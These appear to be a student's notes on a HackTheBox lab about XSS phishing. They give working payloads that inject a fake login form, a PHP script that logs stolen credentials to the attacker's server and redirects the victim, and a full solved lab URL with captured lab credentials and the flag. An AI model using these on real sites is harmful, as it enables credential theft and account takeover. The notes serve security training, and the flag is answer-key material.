# Phishing (via XSS)

> Section notes: using XSS to inject fake login forms, clean up the page, and capture credentials end-to-end.

---

## 1. Overview

- Phishing attacks use **legitimate-looking content** to trick victims into handing over sensitive info.
- A common XSS phishing method: inject a **fake login form** that sends credentials to the **attacker's server**.
- Stolen credentials can be used to **log in as the victim** and take over their account.

### Use case: phishing simulations
- If you find XSS in an organization's web app, you can use this attack as a **phishing simulation**.
- Helps evaluate **employee security awareness**, especially when they trust the vulnerable app.

---

## 2. Target & XSS Discovery

### Target app
- An **Online Image Viewer** at `/phishing`.
- Takes a `url` parameter and displays the image.

```
http://SERVER_IP/phishing/index.php?url=https://www.hackthebox.eu/images/logo-htb.svg
```

### Initial test payload fails

```
http://SERVER_IP/phishing/index.php?url=<script>alert(window.origin)</script>
```

- Result: nothing executes, just a **dead image icon**.

### What to do
- Run the **XSS Discovery process** (covered earlier) to find a **working payload**.
- **Tip:** check how your input appears in the **HTML source** after submission to figure out the right injection context.

---

## 3. Building the Fake Login Form

### Basic login form HTML

```html
<h3>Please login to continue</h3>
<form action=http://OUR_IP>
    <input type="username" name="username" placeholder="Username">
    <input type="password" name="password" placeholder="Password">
    <input type="submit" name="submit" value="Login">
</form>
```

- `OUR_IP` = your VM's IP (find with `ip a`, under `tun0`).
- This is the server you'll later **listen on** to capture credentials.

### Injecting it with `document.write()`
- Minify the HTML into a **single line**.
- Wrap it inside `document.write()`:

```javascript
document.write('<h3>Please login to continue</h3><form action=http://OUR_IP><input type="username" name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" name="submit" value="Login"></form>');
```

- Inject this **in place of** `alert(window.origin)` in your working XSS payload.
- This is a **Reflected XSS**, so the payload goes into the **URL parameter**, then you send that URL (as in the Reflected XSS section).

---

## 4. Cleaning Up the Page

### Problem
- The original **URL input field** is still shown, which undermines the "Please login to continue" message.

### Fix: remove the original form
- Find the element's `id` using the **Page Inspector Picker**: `CTRL+SHIFT+C`, then click the element.
- Found: the URL form has `id='urlform'`.

```html
<form role="form" action="index.php" method="GET" id='urlform'>
    <input type="text" placeholder="Image URL" name="url">
</form>
```

### Remove it with JavaScript

```javascript
document.getElementById('urlform').remove();
```

### Combined payload so far

```javascript
document.write('<h3>Please login to continue</h3><form action=http://OUR_IP><input type="username" name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" name="submit" value="Login"></form>');document.getElementById('urlform').remove();
```

### Remaining leftover HTML
- A bit of the **original page HTML** still shows after the injected form.
- Fix: **comment it out** by adding an HTML opening comment right after the payload:

```html
...PAYLOAD... <!--
```

- Result: the page now **looks like a legitimate login page**.

### Final step
- Copy the **full URL** containing the complete payload.
- This is what gets sent to the victim.
- Test it yourself first to confirm the fake login page displays correctly.

---

## 5. Credential Stealing

### Why a basic listener isn't enough (yet)
- Logging in against the fake form sends a request to `OUR_IP`.
- With **nothing listening**, the victim sees `This site can't be reached`.

### Step 1: Test with netcat

```shell
sudo nc -lvnp 80
```

- Submit `test:test` in the form.
- Netcat output:

```
connect to [10.10.XX.XX] from (UNKNOWN) [10.10.XX.XX] XXXXX
GET /?username=test&password=test&submit=Login HTTP/1.1
Host: 10.10.XX.XX
...SNIP...
```

- Credentials appear directly in the **GET request URL**: `/?username=test&password=test`.

### Problem with netcat
- It doesn't handle HTTP properly.
- The victim gets an **"Unable to connect"** error, which can raise **suspicion**.

### Step 2: Use a PHP script instead

**`index.php`** (save in `/tmp/tmpserver/`):

```php
<?php
if (isset($_GET['username']) && isset($_GET['password'])) {
    $file = fopen("creds.txt", "a+");
    fputs($file, "Username: {$_GET['username']} | Password: {$_GET['password']}\n");
    header("Location: http://SERVER_IP/phishing/index.php");
    fclose($file);
    exit();
}
?>
```

- Logs credentials to `creds.txt`.
- **Redirects the victim back** to the real Image Viewer page, so they think login succeeded.

### Start the PHP server

```shell
mkdir /tmp/tmpserver
cd /tmp/tmpserver
vi index.php   # write the script above
sudo php -S 0.0.0.0:80
```

### Result
- Victim logs in → gets **redirected** to the real page (looks normal).
- Check captured creds:

```shell
cat creds.txt
```
```
Username: test | Password: test
```

### Final step
- Start the PHP server.
- Send the **crafted URL** (with the XSS payload) to the victim.
- Once they log in, you capture their **credentials** and can use them to access their account.

---

## 6. Full Attack Workflow (Quick Reference)

1. Find a working XSS payload against the target form/parameter.
2. Build a **fake login form** in HTML, pointing `action` to your IP.
3. Minify the HTML and inject it via `document.write()`.
4. Identify the **original form's `id`** with the Inspector Picker.
5. Remove the original form with `document.getElementById(id).remove()`.
6. Comment out any leftover original HTML with `<!--`.
7. Copy the **final malicious URL**.
8. Write a **PHP script** to log credentials and redirect the victim back.
9. Start the PHP server: `sudo php -S 0.0.0.0:80`.
10. Send the URL to the victim and monitor `creds.txt`.

---

## 7. Key Takeaways

- XSS phishing injects a **believable fake form** instead of a simple `alert()`.
- `document.write()` is the key function for **injecting HTML via JavaScript**.
- Removing the original element (`.remove()`) and **commenting out leftovers** makes the fake page convincing.
- A plain **netcat listener** captures credentials but breaks the user experience (connection error).
- A small **PHP script** that logs creds and **redirects** keeps the attack **stealthy**.
- Credentials typically arrive as **GET parameters** in the request to your server.

---

## 8. Quick Recall (self-test)

- [ ] Why does a phishing XSS attack use `document.write()` instead of just `alert()`?
- [ ] How do you find the `id` of an HTML element to remove it?
- [ ] What JavaScript function removes an element by its id?
- [ ] Why comment out leftover HTML instead of leaving it?
- [ ] Why is a basic netcat listener not ideal for this attack?
- [ ] What does the PHP script do differently from the netcat listener?
- [ ] Where do the stolen credentials end up?

---

## 9. To Revisit / Work On

- [ ] Redo the Image Viewer lab and find a working payload on `url`
- [ ] Build and test the fake login form HTML locally first
- [ ] Use the Inspector Picker to find the original form's id
- [ ] Chain `document.write()` + `.remove()` + `<!--` into one payload
- [ ] Set up the netcat listener and observe the raw GET request
- [ ] Write and run the PHP credential logger
- [ ] Walk through the full attack end-to-end and confirm `creds.txt` output
- [ ] Add screenshots of each stage (initial form, fake login, netcat/PHP output) below

---

## 10. My Notes

<!-- Add your own observations, payloads tried, lab results, questions -->

Question 1
Try to find a working XSS payload for the Image URL form found at '/phishing' in the above server, and then use what you learned in this section to prepare a malicious URL that injects a malicious login form. Then visit '/phishing/send.php' to send the URL to the victim, and they will log into the malicious login form. If you did everything correctly, you should receive the victim's login credentials, which you can use to login to '/phishing/login.php' and obtain the flag.

> python xsstrike.py -u "http://10.129.106.248/phishing/index.php?url=https://www.hackthebox.eu/images/logo-htb.svg"
[+] Payload: '><d3V%0donMOuseOvER%09=%09confirm()%0dx>v3dm0s 
[!] Efficiency: 100 
[!] Confidence: 9 

so since that works and the main thing in the payload is '> . I change the payload to '><svg onload=alert(window.origin)>.

in brower : http://10.129.106.248/phishing/index.php?url=%27%3E%3Csvg%20onload%3D%22document.write(%27%3Ch3%3EPlease%20login%20to%20continue%3C/h3%3E%3Cform%20action=http://10.10.17.43%3E%3Cinput%20type=username%20name=username%20placeholder=Username%3E%3Cinput%20type=password%20name=password%20placeholder=Password%3E%3Cinput%20type=submit%20name=submit%20value=Login%3E%3C/form%3E%27)%3Bdocument.getElementById(%27urlform%27).remove()%3B%22%3Ev%3C!--

so it working fine

> mkdir /tmp/tmpserver
> cd /tmp/tmpserver
> nano index.php
then i copied :
<?php
if (isset($_GET['username']) && isset($_GET['password'])) {
    $file = fopen("creds.txt", "a+");
    fputs($file, "Username: {$_GET['username']} | Password: {$_GET['password']}\n");
    header("Location: http://10.129.106.248/phishing/index.php");
    fclose($file);
    exit();
}
?>

> sudo php -S 0.0.0.0:80

then i sent the payload's url to  http://10.129.106.248/phishing/send.php

then i retrive 
[Tue Nov 10 02:10:28 2026] 10.129.106.248:45346 [302]: GET /?username=admin&password=p1zd0nt57341myp455&submit=Login

then i login in on
http://10.129.106.248/phishing/login.php

Answer : HTB{r3f13c73d_cr3d5_84ck_2_m3} 